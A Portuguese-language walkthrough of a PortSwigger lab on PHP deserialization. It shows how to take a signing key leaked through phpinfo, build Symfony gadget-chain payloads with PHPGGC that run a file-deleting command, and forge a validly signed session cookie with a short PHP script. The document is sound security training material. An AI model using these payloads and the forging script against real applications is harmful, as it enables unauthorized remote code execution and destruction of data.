# Lab 06 — Exploiting PHP Deserialization with a Pre-built Gadget Chain

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-exploiting-php-deserialization-with-a-pre-built-gadget-chain  
**Categoria:** Insecure Deserialization

## Objetivo
Usar PHPGGC com a gadget chain do Symfony para executar RCE assinando o payload com a chave secreta extraída do phpinfo.

## Vulnerabilidade
O cookie é assinado com HMAC-SHA1 para evitar adulteração. No entanto, o phpinfo está exposto publicamente e revela a `SECRET_KEY` usada para assinar os cookies. Com a chave em mãos, é possível gerar um cookie malicioso com assinatura válida usando PHPGGC para criar a gadget chain do Symfony.

## Passos para resolver
1. Faça login com `wiener:peter` e examine o cookie no Inspector do Burp
2. O cookie é Base64 com um payload serializado + assinatura HMAC-SHA1
3. Tente modificar o cookie — a mensagem de erro revela: **Symfony 4.3.6**
4. Acesse `/cgi-bin/phpinfo.php` e localize a variável `SECRET_KEY`
5. Gere o payload malicioso com PHPGGC:
   ```bash
   ./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
   ```
6. Use o script PHP abaixo para assinar o payload com a chave secreta:
   ```php
   <?php
   $payload = base64_decode('PAYLOAD_BASE64_AQUI');
   $secretKey = 'SECRET_KEY_AQUI';
   $cookie = base64_encode($payload);
   $hmac = hash_hmac('sha1', $cookie, $secretKey);
   echo urlencode($cookie . ':' . $hmac);
   ?>
   ```
7. Execute: `php assinar.php`
8. Substitua o cookie de sessão pelo valor gerado e envie

## Payload
```bash
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

Outros gadget chains PHPGGC para Symfony:
```bash
./phpggc Symfony/RCE1 exec 'rm /home/carlos/morale.txt' | base64
./phpggc Symfony/RCE2 exec 'rm /home/carlos/morale.txt' | base64
./phpggc Symfony/RCE3 exec 'rm /home/carlos/morale.txt' | base64
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64
```

## Por que funciona
O phpinfo expõe variáveis de ambiente e configurações do servidor, incluindo a `SECRET_KEY`. Essa chave é usada pelo framework Symfony para verificar a integridade dos cookies. Com a chave, o atacante pode gerar um objeto PHP serializado malicioso usando PHPGGC (que contém gadget chains pré-mapeadas para frameworks populares) e assiná-lo com HMAC-SHA1 usando a chave vazada. O servidor aceita o cookie como legítimo e desserializa o payload, executando o comando via a gadget chain do Symfony.
